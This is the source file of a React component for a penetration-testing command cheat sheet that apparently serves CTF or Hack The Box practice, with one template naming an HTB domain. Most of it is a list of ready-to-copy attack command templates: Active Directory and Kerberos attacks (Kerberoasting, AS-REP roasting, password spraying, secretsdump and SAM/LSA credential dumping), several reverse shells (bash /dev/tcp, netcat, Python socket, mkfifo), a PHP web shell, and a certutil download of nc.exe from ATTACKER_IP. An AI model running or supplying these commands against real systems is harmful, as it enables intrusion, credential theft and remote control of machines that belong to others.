"use client"

import type React from "react"

import { useState, useMemo } from "react"
import { Input } from "@/components/ui/input"
import { Button } from "@/components/ui/button"
import { Tabs, TabsList, TabsTrigger } from "@/components/ui/tabs"
import { Checkbox } from "@/components/ui/checkbox"
import { Label } from "@/components/ui/label"
import { DropdownMenu, DropdownMenuTrigger, DropdownMenuContent, DropdownMenuItem } from "@/components/ui/dropdown-menu"
import { ChevronDown } from 'lucide-react'
import { toast } from "sonner" // Assuming sonner is available for toasts

interface Command {
id: string
category: "active-directory" | "kerberos" | "web" | "usefull" | "revshell"
type: "enumeration" | "exploitation" | "post-exploitation" | "shell"
template: string
}

const allCommands: Command[] = [
{
  id: "nmap-scan",
  category: "active-directory",
  type: "enumeration",
  template: "nmap -p--open -sS --min-rate 5000 -n -Pn {{IP}} -vvv",
},
{
  id: "etc-hosts",
  category: "active-directory",
  type: "enumeration",
  template: "echo '{{IP}} {{DC.DOMAIN}} {{DOMAIN}}' >> /etc/hosts",
},
{
  id: "smbclient-list",
  category: "active-directory",
  type: "enumeration",
  template: "smbclient -L //{{IP}} -U {{USER}}",
},
{
  id: "impacket-lookupsid",
  category: "active-directory",
  type: "enumeration",
  template: "impacket-lookupsid {{DOMAIN}}/{{USER}}@{{IP}}",
},
{
  id: "netexec-krb5",
  category: "kerberos",
  type: "exploitation",
  template: "netexec smb {{IP}} --generate-krb5-file filename.conf",
},
{
  id: "netexec-rid-brute",
  category: "active-directory",
  type: "exploitation",
  template: "netexec smb {{IP}} -u '{{USER}}' -p '{{PASSWORD}}' --rid-brute",
},
{
  id: "netexec-shares",
  category: "active-directory",
  type: "enumeration",
  template: "netexec smb {{IP}} -u '{{USER}}' -p '{{PASSWORD}}' --shares",
},
{
  id: "netexec-pass-pol",
  category: "active-directory",
  type: "enumeration",
  template: "netexec smb {{IP}} -u '{{USER}}' -p '{{PASSWORD}}' --pass-pol",
},
{
  id: "netexec-ldap-users",
  category: "active-directory",
  type: "enumeration",
  template: "netexec ldap {{IP}} -u '{{USER}}' -p '{{PASSWORD}}' --users",
},
{
  id: "bloodhound-python",
  category: "active-directory",
  type: "exploitation",
  template: "bloodhound-python -d {{DOMAIN}} -u {{USER}} -p '{{PASSWORD}}' -ns {{IP}} -c all",
},
{
  id: "kerbrute-userenum",
  category: "kerberos",
  type: "enumeration",
  template:
    "kerbrute userenum --dc {{IP}} -d {{DOMAIN}} /usr/share/wordlists/seclists/Usernames/xato-net-10-million-passwords.txt",
},
{
  id: "rpcclient-null",
  category: "active-directory",
  type: "enumeration",
  template: 'rpcclient -U "" -N {{IP}}',
},
{
  id: "certipy-ad-find",
  category: "active-directory",
  type: "exploitation",
  template: "certipy-ad find -u {{USER}} -p '{{PASSWORD}}' -dn {{DOMAIN}} -dc-ip {{IP}} -vulnerable",
},
{
  id: "dirsearch",
  category: "web",
  type: "enumeration",
  template: "dirsearch -u {{URL}} -e php,cgi,htm,html,md,shtm,shtml,js,txt,bak,zip,old,conf,log,pl,asp,aspx,jsp,sql,db,sqlite,mdb,tar,gz,7z,rar,json,xml,yml,yaml,ini,java,py,rb,php3,php4,php5,vuln --random-agent --recursive -R 3 -t 70 --exclude-status=404 --follow-redirects",
},
{
  id: "gobuster-dir",
  category: "web",
  type: "enumeration",
  template: "gobuster dir -u {{URL}} -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt",
},
{
  id: "gobuster-vhost",
  category: "web",
  type: "enumeration",
  template: "gobuster vhost -u {{URL}} --append-domain -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt",
},
{
  id: "wpscan",
  category: "web",
  type: "enumeration",
  template: "wpscan --url {{URL}} --disable-tls-checks --api-token 'YOUR_TOKEN' -e at -e ap -e u --plugins-detection aggressive",
},
{
  id: "nuclei",
  category: "web",
  type: "enumeration",
  template: "nuclei -u {{URL}}",
},
{
  id: "nikto",
  category: "web",
  type: "enumeration",
  template: "nikto -h {{URL}}",
},
{
  id: "hydra-ftp",
  category: "web",
  type: "exploitation",
  template: "hydra -l {{USER}} -P /usr/share/wordlists/rockyou.txt ftp://{{IP}}",
},
{
  id: "git-dumper",
  category: "web",
  type: "exploitation",
  template: "python3 git_dumper.py {{URL}} git_dump",
},
{
  id: "wget-pspy",
  category: "usefull",
  type: "shell",
  template: "wget {{URL}}/pspy",
},
{
  id: "wget-linpeas",
  category: "usefull",
  type: "shell",
  template: "wget {{URL}}/linpeas.sh",
},
{
  id: "certutil-nc",
  category: "usefull",
  type: "shell",
  template: "certutil.exe -urlcache -f http://ATTACKER_IP/nc.exe nc.exe",
},
{
  id: "find-suid",
  category: "usefull",
  type: "shell",
  template: "find / -perm -4000 2>/dev/null",
},
{
  id: "grep-password",
  category: "usefull",
  type: "shell",
  template: "grep -r --color=always 'password' .",
},
{
  id: "getcap",
  category: "usefull",
  type: "shell",
  template: "getcap -r / 2>/dev/null",
},
{
  id: "python-pty",
  category: "usefull",
  type: "shell",
  template: "python -c 'import pty; pty.spawn(\"/bin/bash\")'",
},
{
  id: "script-bash",
  category: "usefull",
  type: "shell",
  template: "script /dev/null -c /bin/bash",
},
{
  id: "stty-raw",
  category: "usefull",
  type: "shell",
  template: "stty raw -echo; fg",
},
{
  id: "showmount",
  category: "usefull",
  type: "shell",
  template: "showmount -e {{DOMAIN}}",
},
{
  id: "bash-revshell",
  category: "revshell",
  type: "shell",
  template: "bash -i >& /dev/tcp/{{IP}}/{{PORT}} 0>&1",
},
{
  id: "nc-exe-revshell",
  category: "revshell",
  type: "shell",
  template: "nc.exe {{IP}} {{PORT}} -e cmd",
},
{
  id: "nc-bin-bash-revshell",
  category: "revshell",
  type: "shell",
  template: "nc -e /bin/bash {{IP}} {{PORT}}",
},
{
  id: "python-revshell",
  category: "revshell",
  type: "shell",
  template: "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{{IP}}\",{{PORT}}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
},
{
  id: "fifo-nc-revshell",
  category: "revshell",
  type: "shell",
  template: "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {{IP}} {{PORT}} >/tmp/f",
},
{
  id: "php-cmd-exec",
  category: "revshell",
  type: "shell",
  template: "<?php system($_GET[\"cmd\"]);?>",
},
{
  id: "impacket-getnpusers",
  category: "kerberos",
  type: "exploitation",
  template: "impacket-GetNPUsers {{DOMAIN}}/ -no-pass -usersfile users.txt -dc-ip {{IP}} -format john",
},
{
  id: "impacket-getuserspns",
  category: "kerberos",
  type: "exploitation",
  template: "impacket-GetUserSPNs -dc-host {{DC.DOMAIN}} -k -no-pass {{DOMAIN}}/{{USER}} -request",
},
{
  id: "nxc-timeroast",
  category: "kerberos",
  type: "exploitation",
  template: "nxc smb {{DC.DOMAIN}} -u {{USER}} -M timeroast -k",
},
{
  id: "john-hash",
  category: "kerberos",
  type: "exploitation",
  template: "john hash --wordlist=/usr/share/wordlists/rockyou.txt",
},
{
  id: "targeted-kerberoast",
  category: "kerberos",
  type: "exploitation",
  template: "python3 targetedKerberoast.py -k --dc-host {{DC.DOMAIN}} -u {{USER}} -d {{DOMAIN}}",
},
{
  id: "impacket-getst",
  category: "kerberos",
  type: "exploitation",
  template: "impacket-getST 'RUSTYKEY.HTB/{{USER}}' -spn 'cifs/{{DC.DOMAIN}}' -impersonate target_user -dc-ip {{IP}} -k -no-pass",
},
{
  id: "username-anarchy",
  category: "kerberos",
  type: "exploitation",
  template: "./username-anarchy --input-file users.txt --select-format first,firstlast,first.last,firstlast[8],first[4]last[4],firstl,f.last,flast,lfirst,l.first,lastf,last,last.f,last.first,FLast,first1,fl,fmlast,firstmiddlelast,fml,FL,FirstLast,First.Last,Last > anarchy_users.txt",
},
{
  id: "evil-winrm-kerberos",
  category: "kerberos",
  type: "post-exploitation",
  template: "evil-winrm -i {{DC.DOMAIN}} -k -u {{USER}} -r {{DOMAIN}}",
},
{
  id: "netexec-ldap-gmsa",
  category: "kerberos",
  type: "post-exploitation",
  template: "netexec ldap {{DC.DOMAIN}} -d {{DOMAIN}} --use-kcache --gmsa,",
},
{
  id: "impacket-mssqlclient-kerberos",
  category: "kerberos",
  type: "post-exploitation",
  template: "impacket-mssqlclient -K '{{DOMAIN}}/{{USER}}@{{DC.DOMAIN}}' -no-pass",
},
{
  id: "impacket-psexec-kerberos",
  category: "kerberos",
  type: "post-exploitation",
  template: "impacket-psexec -k -no-pass '{{DOMAIN}}/{{USER}}@{{DC.DOMAIN}}'",
},
{
  id: "impacket-secretsdump-kerberos",
  category: "kerberos",
  type: "post-exploitation",
  template: "impacket-secretsdump -k -no-pass {{DOMAIN}}/{{USER}}@{{DC.DOMAIN}}",
},
{
  id: "impacket-wmiexec-kerberos",
  category: "kerberos",
  type: "post-exploitation",
  template: "impacket-wmiexec -k -no-pass {{DOMAIN}}/{{USER}}@{{DC.DOMAIN}}",
},
{
  id: "netexec-smb-sam-kerberos",
  category: "kerberos",
  type: "post-exploitation",
  template: "netexec smb {{DC.DOMAIN}} -d {{DOMAIN}} --use-kcache --sam",
},
{
  id: "netexec-smb-lsa-kerberos",
  category: "kerberos",
  type: "post-exploitation",
  template: "netexec smb {{DC.DOMAIN}} -d {{DOMAIN}} --use-kcache --lsa",
},
{
  id: "certipy-ad-auth-kerberos",
  category: "kerberos",
  type: "post-exploitation",
  template: "certipy-ad auth -pfx administrator.pfx -ldap-shell -dc-ip {{IP}}",
},
{
  id: "netexec-smb-generate-krb5",
  category: "kerberos",
  type: "enumeration",
  template: "netexec smb {{DOMAIN}} -k -u {{USER}} --generate-krb5-file filename.conf",
},
{
  id: "export-krb5ccname",
  category: "kerberos",
  type: "enumeration",
  template: "export KRB5CCNAME=\"$PWD/{{USER}}.ccache\"",
},
{
  id: "bloodhound-python-kerberos",
  category: "kerberos",
  type: "enumeration",
  template: "bloodhound-python -d {{DOMAIN}} -u {{USER}} -ns {{IP}} -c all -k -no-pass",
},
{
  id: "netexec-smb-kcache-users",
  category: "kerberos",
  type: "enumeration",
  template: "netexec smb {{DC.DOMAIN}} -d {{DOMAIN}} --use-kcache --users",
},
{
  id: "netexec-smb-kcache-shares",
  category: "kerberos",
  type: "enumeration",
  template: "netexec smb {{DC.DOMAIN}} -d {{DOMAIN}} --use-kcache --shares",
},
{
  id: "netexec-smb-kcache-pass-pol",
  category: "kerberos",
  type: "enumeration",
  template: "netexec smb {{DC.DOMAIN}} -d {{DOMAIN}} --use-kcache --pass-pol",
},
{
  id: "netexec-smb-kcache-rid-brute",
  category: "kerberos",
  type: "enumeration",
  template: "netexec smb {{DC.DOMAIN}} -d {{DOMAIN}} --use-kcache --rid-brute",
},
{
  id: "netexec-ldap-kcache-users",
  category: "kerberos",
  type: "enumeration",
  template: "netexec ldap {{DC.DOMAIN}} -d {{DOMAIN}} --use-kcache --users",
},
{
  id: "impacket-smbclient-k",
  category: "kerberos",
  type: "enumeration",
  template: "impacket-smbclient -k '{{DOMAIN}}/{{USER}}@{{DC.DOMAIN}}' -no-pass",
},
{
  id: "impacket-lookupsid-k",
  category: "kerberos",
  type: "enumeration",
  template: "impacket-lookupsid -k -no-pass {{DOMAIN}}/{{USER}}@{{DC.DOMAIN}}",
},
{
  id: "certipy-ad-find-k",
  category: "kerberos",
  type: "enumeration",
  template: "certipy-ad find -k -no-pass -u {{USER}}@{{DOMAIN}} -target {{DC.DOMAIN}} -dc-host {{DC.DOMAIN}} -dc-ip {{IP}} -vulnerable",
},
{
  id: "enum4linux",
  category: "active-directory",
  type: "enumeration",
  template: "enum4linux {{IP}}",
},
{
  id: "enum4linux-ng",
  category: "active-directory",
  type: "enumeration",
  template: "enum4linux-ng {{IP}}",
},
{
  id: "ssh-user-ip",
  category: "active-directory",
  type: "enumeration",
  template: "ssh {{USER}}@{{IP}}",
},
{
  id: "ssh-id-rsa",
  category: "active-directory",
  type: "enumeration",
  template: "ssh {{USER}}@{{IP}} -i id_rsa",
},
{
  id: "ftp-a",
  category: "active-directory",
  type: "enumeration",
  template: "ftp -a {{IP}}",
},
{
  id: "ftp-user-ip",
  category: "active-directory",
  type: "enumeration",
  template: "ftp {{USER}}@{{IP}}",
},
{
  id: "impacket-getnpusers-ad",
  category: "active-directory",
  type: "exploitation",
  template: "impacket-GetNPUsers {{DOMAIN}}/ -no-pass -usersfile users.txt -dc-ip {{IP}} -format john",
},
{
  id: "impacket-getuserspns-ad",
  category: "active-directory",
  type: "exploitation",
  template: "impacket-GetUserSPNs -dc-ip {{IP}} {{DOMAIN}}/{{USER}}:'{{PASSWORD}}' -request",
},
{
  id: "impacket-gettgt-ad",
  category: "active-directory",
  type: "exploitation",
  template: "impacket-getTGT {{DOMAIN}}/'{{USER}}':'{{PASSWORD}}' -dc-ip {{IP}}",
},
{
  id: "john-hash-ad",
  category: "active-directory",
  type: "exploitation",
  template: "john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt",
},
{
  id: "netexec-smb-password-file",
  category: "active-directory",
  type: "exploitation",
  template: "netexec smb {{IP}} -u {{USER}} -p password.txt --continue-on-succes",
},
{
  id: "netexec-smb-users-file",
  category: "active-directory",
  type: "exploitation",
  template: "netexec smb {{IP}} -u users.txt -p '{{PASSWORD}}' --continue-on-succes",
},
{
  id: "targeted-kerberoast-ad",
  category: "active-directory",
  type: "exploitation",
  template: "python3 targetedKerberoast.py -v -d {{DOMAIN}} -u {{USER}} -p '{{PASSWORD}}' --request-user TARGET_USER",
},
{
  id: "rlwrap-nc",
  category: "active-directory",
  type: "exploitation",
  template: "rlwrap -cAr nc -nlvp {{PORT}}",
},
{
  id: "impacket-getst-ad",
  category: "active-directory",
  type: "exploitation",
  template: "impacket-getST -spn 'cifs/{{DC.DOMAIN}}' -impersonate 'target_user' '{{DOMAIN}}/{{USER}}:{{PASSWORD}}'",
},
{
  id: "username-anarchy-ad",
  category: "active-directory",
  type: "exploitation",
  template: "./username-anarchy --input-file users.txt --select-format first,firstlast,first.last,firstlast[8],first[4]last[4],firstl,f.last,flast,lfirst,l.first,lastf,last,last.f,last.first,FLast,first1,fl,fmlast,firstmiddlelast,fml,FL,FirstLast,First.Last,Last > anarchy_users.txt",
},
{
  id: "evil-winrm",
  category: "active-directory",
  type: "post-exploitation",
  template: "evil-winrm -i {{DOMAIN}} -u {{USER}} -p '{{PASSWORD}}'",
},
{
  id: "xfreerdp",
  category: "active-directory",
  type: "post-exploitation",
  template: "xfreerdp3 /u:{{USER}} /p:'{{PASSWORD}}' /v:{{IP}}",
},
{
  id: "impacket-mssqlclient",
  category: "active-directory",
  type: "post-exploitation",
  template: "impacket-mssqlclient {{USER}}@{{IP}} -windows-auth",
},
{
  id: "impacket-psexec",
  category: "active-directory",
  type: "post-exploitation",
  template: "impacket-psexec {{DOMAIN}}/{{USER}}:'{{PASSWORD}}'@{{IP}}",
},
{
  id: "impacket-secretsdump",
  category: "active-directory",
  type: "post-exploitation",
  template: "impacket-secretsdump {{DOMAIN}}/{{USER}}:'{{PASSWORD}}'@{{IP}}",
},
{
  id: "impacket-secretsdump-local",
  category: "active-directory",
  type: "post-exploitation",
  template: "impacket-secretsdump -system SYSTEM -ntds ntds.dit LOCAL",
},
{
  id: "impacket-wmiexec",
  category: "active-directory",
  type: "post-exploitation",
  template: "impacket-wmiexec {{DOMAIN}}/{{USER}}:'{{PASSWORD}}'@{{IP}}",
},
{
  id: "netexec-ldap-gmsa",
  category: "active-directory",
  type: "post-exploitation",
  template: "netexec ldap {IP} -u {{USER}} -p '{{PASSWORD}} -d {{DOMAIN}} --gmsa,",
},
{
  id: "gmsa-dumper",
  category: "active-directory",
  type: "post-exploitation",
  template: "python3 gMSADumper.py -u {{USER}} -p '{{PASSWORD}}' -d {{DOMAIN}}",
},
{
  id: "netexec-smb-sam",
  category: "active-directory",
  type: "post-exploitation",
  template: "netexec smb {{IP}} --local-auth -u {{USER}} -p '{{PASSWORD}}' --sam",
},
{
  id: "netexec-smb-lsa",
  category: "active-directory",
  type: "post-exploitation",
  template: "netexec smb {{IP}} --local-auth -u {{USER}} -p '{{PASSWORD}}' --lsa",
},
{
  id: "impacket-reg",
  category: "active-directory",
  type: "post-exploitation",
  template: "impacket-reg {{DOMAIN}}/{{USER}}:{{PASSWORD}}@{{IP}} query -keyName HKLM\\SOFTWARE\\",
},
{
  id: "certipy-ad-auth",
  category: "active-directory",
  type: "post-exploitation",
  template: "certipy-ad auth -pfx administrator.pfx -ldap-shell -dc-ip {{IP}}",
},
]

export default function Component() {
const [url, setUrl] = useState("")
const [ip, setIp] = useState("")
const [port, setPort] = useState("")
const [user, setUser] = useState("")
const [password, setPassword] = useState("")
const [domain, setDomain] = useState("")
const [dcDomain, setDcDomain] = useState("")
const [searchTerm, setSearchTerm] = useState("")
const [activeTab, setActiveTab] = useState<Command["category"]>("active-directory")
const [selectedTypes, setSelectedTypes] = useState<Record<Command["type"], boolean>>({
  enumeration: true,
  exploitation: true,
  "post-exploitation": true,
  shell: true,
})

const replacePlaceholders = (template: string) => {
  return template
    .replace(/{{URL}}/g, url)
    .replace(/{{IP}}/g, ip)
    .replace(/{{PORT}}/g, port)
    .replace(/{{USER}}/g, user)
    .replace(/{{PASSWORD}}/g, password)
    .replace(/{{DOMAIN}}/g, domain)
    .replace(/{{DC.DOMAIN}}/g, dcDomain)
}

const filteredCommands = useMemo(() => {
  return allCommands
    .filter((cmd) => cmd.category === activeTab)
    .filter((cmd) => selectedTypes[cmd.type])
    .filter(
      (cmd) =>
        cmd.template.toLowerCase().includes(searchTerm.toLowerCase()) ||
        cmd.id.toLowerCase().includes(searchTerm.toLowerCase()),
    )
}, [activeTab, selectedTypes, searchTerm])

const handleCopy = (text: string) => {
  navigator.clipboard.writeText(text)
  toast.success("Command copied to clipboard!")
}

const handleTypeChange = (type: Command["type"], checked: boolean) => {
  setSelectedTypes((prev) => ({ ...prev, [type]: checked }))
}

return (
  <div className="min-h-screen bg-black text-white font-mono p-4 md:p-8">
    <header className="flex items-center justify-between border-b border-white/20 pb-4 mb-8">
      <h1 className="text-2xl font-bold">NETRUNNERS</h1>
      <nav className="hidden md:flex space-x-6 text-sm">
        <Link href="#" className="hover:text-gray-400">
          COMMANDS
        </Link>
        <Link href="#" className="hover:text-gray-400">
          WRITEUPS
        </Link>
        <Link href="#" className="hover:text-gray-400">
          SUPPORT
        </Link>
        <Link href="#" className="hover:text-gray-400">
          ABOUT
        </Link>
      </nav>
      <DropdownMenu>
        <DropdownMenuTrigger asChild>
          <Button variant="outline" className="bg-black text-white border-white/20 hover:bg-gray-900">
            DEFAULT <ChevronDown className="ml-2 h-4 w-4" />
          </Button>
        </DropdownMenuTrigger>
        <DropdownMenuContent className="bg-black border-white/20 text-white">
          <DropdownMenuItem className="hover:bg-gray-800 cursor-pointer">Option 1</DropdownMenuItem>
          <DropdownMenuItem className="hover:bg-gray-800 cursor-pointer">Option 2</DropdownMenuItem>
        </DropdownMenuContent>
      </DropdownMenu>
    </header>

    <div className="grid grid-cols-1 lg:grid-cols-3 gap-8">
      {/* Left Column: Inputs */}
      <div className="lg:col-span-1 space-y-4">
        <Input
          placeholder="Search command..."
          className="bg-black border border-white/20 text-white placeholder:text-gray-500 focus:ring-0 focus:border-white"
          value={searchTerm}
          onChange={(e) => setSearchTerm(e.target.value)}
        />

        <div className="space-y-2">
          <div className="flex items-center border border-white/20 p-2">
            <Label htmlFor="url-input" className="w-24 text-sm">
              URL
            </Label>
            <Input
              id="url-input"
              className="flex-1 bg-black border-none text-white focus:ring-0"
              value={url}
              onChange={(e) => setUrl(e.target.value)}
            />
          </div>
          <div className="flex items-center border border-white/20 p-2">
            <Label htmlFor="ip-input" className="w-24 text-sm">
              IP
            </Label>
            <Input
              id="ip-input"
              className="flex-1 bg-black border-none text-white focus:ring-0"
              value={ip}
              onChange={(e) => setIp(e.target.value)}
            />
          </div>
          <div className="flex items-center border border-white/20 p-2">
            <Label htmlFor="port-input" className="w-24 text-sm">
              PORT
            </Label>
            <Input
              id="port-input"
              className="flex-1 bg-black border-none text-white focus:ring-0"
              value={port}
              onChange={(e) => setPort(e.target.value)}
            />
          </div>
          <div className="flex items-center border border-white/20 p-2">
            <Label htmlFor="user-input" className="w-24 text-sm">
              USER
            </Label>
            <Input
              id="user-input"
              className="flex-1 bg-black border-none text-white focus:ring-0"
              value={user}
              onChange={(e) => setUser(e.target.value)}
            />
          </div>
          <div className="flex items-center border border-white/20 p-2">
            <Label htmlFor="password-input" className="w-24 text-sm">
              PASSWORD
            </Label>
            <Input
              id="password-input"
              type="password"
              className="flex-1 bg-black border-none text-white focus:ring-0"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
            />
          </div>
          <div className="flex items-center border border-white/20 p-2">
            <Label htmlFor="domain-input" className="w-24 text-sm">
              DOMAIN
            </Label>
            <Input
              id="domain-input"
              className="flex-1 bg-black border-none text-white focus:ring-0"
              value={domain}
              onChange={(e) => setDomain(e.target.value)}
            />
          </div>
          <div className="flex items-center border border-white/20 p-2">
            <Label htmlFor="dc-domain-input" className="w-24 text-sm">
              DC.DOMAIN
            </Label>
            <Input
              id="dc-domain-input"
              className="flex-1 bg-black border-none text-white focus:ring-0"
              value={dcDomain}
              onChange={(e) => setDcDomain(e.target.value)}
            />
          </div>
        </div>
      </div>

      {/* Right Column: Commands */}
      <div className="lg:col-span-2 space-y-4">
        <Tabs
          value={activeTab}
          onValueChange={(value) => setActiveTab(value as Command["category"])}
          className="w-full"
        >
          <TabsList className="grid w-full grid-cols-2 md:grid-cols-5 bg-black border border-white/20">
            <TabsTrigger
              value="active-directory"
              className="data-[state=active]:bg-white/10 data-[state=active]:text-white text-white/70 hover:text-white rounded-none border-r border-white/20 last:border-r-0"
            >
              ACTIVE DIRECTORY
            </TabsTrigger>
            <TabsTrigger
              value="kerberos"
              className="data-[state=active]:bg-white/10 data-[state=active]:text-white text-white/70 hover:text-white rounded-none border-r border-white/20 last:border-r-0"
            >
              KERBEROS
            </TabsTrigger>
            <TabsTrigger
              value="web"
              className="data-[state=active]:bg-white/10 data-[state=active]:text-white text-white/70 hover:text-white rounded-none border-r border-white/20 last:border-r-0"
            >
              WEB
            </TabsTrigger>
            <TabsTrigger
              value="usefull"
              className="data-[state=active]:bg-white/10 data-[state=active]:text-white text-white/70 hover:text-white rounded-none border-r border-white/20 last:border-r-0"
            >
              USEFULL
            </TabsTrigger>
            <TabsTrigger
              value="revshell"
              className="data-[state=active]:bg-white/10 data-[state=active]:text-white text-white/70 hover:text-white rounded-none"
            >
              REVSHELL
            </TabsTrigger>
          </TabsList>
          <div className="flex flex-wrap gap-4 py-4">
            <div className="flex items-center space-x-2">
              <Checkbox
                id="enumeration"
                checked={selectedTypes.enumeration}
                onCheckedChange={(checked) => handleTypeChange("enumeration", !!checked)}
                className="border-white/50 data-[state=checked]:bg-white data-[state=checked]:text-black"
              />
              <Label htmlFor="enumeration" className="text-sm font-normal">
                Enumeration
              </Label>
            </div>
            <div className="flex items-center space-x-2">
              <Checkbox
                id="exploitation"
                checked={selectedTypes.exploitation}
                onCheckedChange={(checked) => handleTypeChange("exploitation", !!checked)}
                className="border-white/50 data-[state=checked]:bg-white data-[state=checked]:text-black"
              />
              <Label htmlFor="exploitation" className="text-sm font-normal">
                Exploitation
              </Label>
            </div>
            <div className="flex items-center space-x-2">
              <Checkbox
                id="post-exploitation"
                checked={selectedTypes["post-exploitation"]}
                onCheckedChange={(checked) => handleTypeChange("post-exploitation", !!checked)}
                className="border-white/50 data-[state=checked]:bg-white data-[state=checked]:text-black"
              />
              <Label htmlFor="post-exploitation" className="text-sm font-normal">
                Post-Exploitation
              </Label>
            </div>
            <div className="flex items-center space-x-2">
              <Checkbox
                id="shell"
                checked={selectedTypes.shell}
                onCheckedChange={(checked) => handleTypeChange("shell", !!checked)}
                className="border-white/50 data-[state=checked]:bg-white data-[state=checked]:text-black"
              />
              <Label htmlFor="shell" className="text-sm font-normal">
                Shell
              </Label>
            </div>
          </div>

          {/* Command List */}
          <div className="space-y-2 border border-white/20 p-4">
            {filteredCommands.length > 0 ? (
              filteredCommands.map((cmd) => (
                <div key={cmd.id} className="flex items-center justify-between border border-white/20 p-2">
                  <span className="text-sm break-all pr-2">{replacePlaceholders(cmd.template)}</span>
                  <Button
                    variant="outline"
                    size="sm"
                    className="ml-auto shrink-0 bg-black text-white border-white/20 hover:bg-gray-900"
                    onClick={() => handleCopy(replacePlaceholders(cmd.template))}
                  >
                    COPY
                  </Button>
                </div>
              ))
            ) : (
              <div className="text-center text-gray-500 py-8">No commands found for the selected criteria.</div>
            )}
          </div>
        </Tabs>
      </div>
    </div>
  </div>
)
}

// Dummy Link component for header navigation
function Link({ href, children, className }: { href: string; children: React.ReactNode; className?: string }) {
return (
  <a href={href} className={className}>
    {children}
  </a>
)
}
